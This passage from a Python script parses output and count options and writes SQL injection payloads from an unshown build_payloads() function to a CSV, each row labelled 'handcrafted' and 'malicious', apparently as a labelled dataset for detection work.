    ap = argparse.ArgumentParser(description="Generate handcrafted SQLi corpus")
    ap.add_argument("--output", type=Path, default=DEFAULT_OUTPUT)
    ap.add_argument("--target", type=int, default=6000,
                    help="Max payloads to emit (default 6000)")
    args = ap.parse_args()

    payloads = build_payloads(args.target)
    args.output.parent.mkdir(parents=True, exist_ok=True)
    with open(args.output, "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=["sql", "source", "label"],
                           quoting=csv.QUOTE_ALL)
        w.writeheader()
        for p in payloads:
            w.writerow({"sql": p, "source": "handcrafted", "label": "malicious"})
    print(f"Wrote {len(payloads)} handcrafted SQLi payloads to {args.output}")


if __name__ == "__main__":
    main()
